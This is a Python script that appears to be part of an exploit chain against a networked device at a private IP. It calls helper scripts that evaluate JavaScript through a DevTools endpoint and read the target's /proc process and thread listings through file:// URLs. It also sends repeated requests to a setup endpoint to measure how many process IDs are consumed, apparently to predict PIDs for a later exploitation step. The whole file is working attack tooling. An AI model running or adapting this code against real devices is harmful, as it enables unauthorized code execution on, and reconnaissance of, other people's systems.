import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def procs(n=3):
    for _ in range(n):
        out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
        try: return json.loads(out.strip().splitlines()[-1])
        except Exception: time.sleep(0.2)
    return None
def tids(pid,name='list_dir2.mjs'):
    out=run("timeout 15 node /tmp/%s 'file:///proc/%d/task/' 700 noback"%(name,pid),16)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return sorted(int(x) for x in d['names'] if x.isdigit())
    except Exception: return []
def last_before(pids, after_max):
    """highest outer pid already used, from /proc listing (authoritative)."""
    return None
def proclist():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///proc/' 1500 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return sorted(int(x) for x in d['names'] if x.isdigit())
    except Exception: return []
def spawn(n, jsfile='/tmp/exploit_spawn_exit.js'):
    return run('timeout 20 node /tmp/cdp_eval.mjs "$(cat %s)"'%jsfile,21)
if __name__=='__main__':
    act=sys.argv[1] if len(sys.argv)>1 else 'none'
    n=int(sys.argv[2]) if len(sys.argv)>2 else 0
    iters=int(sys.argv[3]) if len(sys.argv)>3 else 2
    # find G: renderer with most threads and stable
    s=procs() or []
    cands=[x['id'] for x in s if x['type']=='renderer']
    best=None;bestn=0
    for c in cands:
        t=tids(c)
        if len(t)>bestn: bestn=len(t);best=c
    if best is None: print(json.dumps({'err':'noG','cands':cands})); sys.exit()
    print('G=%d ntasks=%d'%(best,bestn),flush=True)
    for it in range(iters):
        t0=tids(best)
        if not t0: print('no tids'); break
        base=t0[-1]
        # do the action, then spawn to reveal how many outer pids were burned
        if act=='eur':
            for _ in range(n): run("curl -s -m 3 -o /dev/null 'http://%s:8008/setup/eureka_info'"%IP,4)
        elif act=='cdp':
            pass
        spawn(5); time.sleep(0.6)
        t1=tids(best)
        if not t1: print('no tids2'); break
        new=[x for x in t1 if x>base]
        gap=[x for x in new if x>base]
        print(json.dumps({'it':it,'act':act,'n':n,'base':base,'new':new[:10],'first':new[0] if new else None,
                          'burned':(new[0]-base-1) if new else None,'maxtid':t1[-1]}),flush=True)
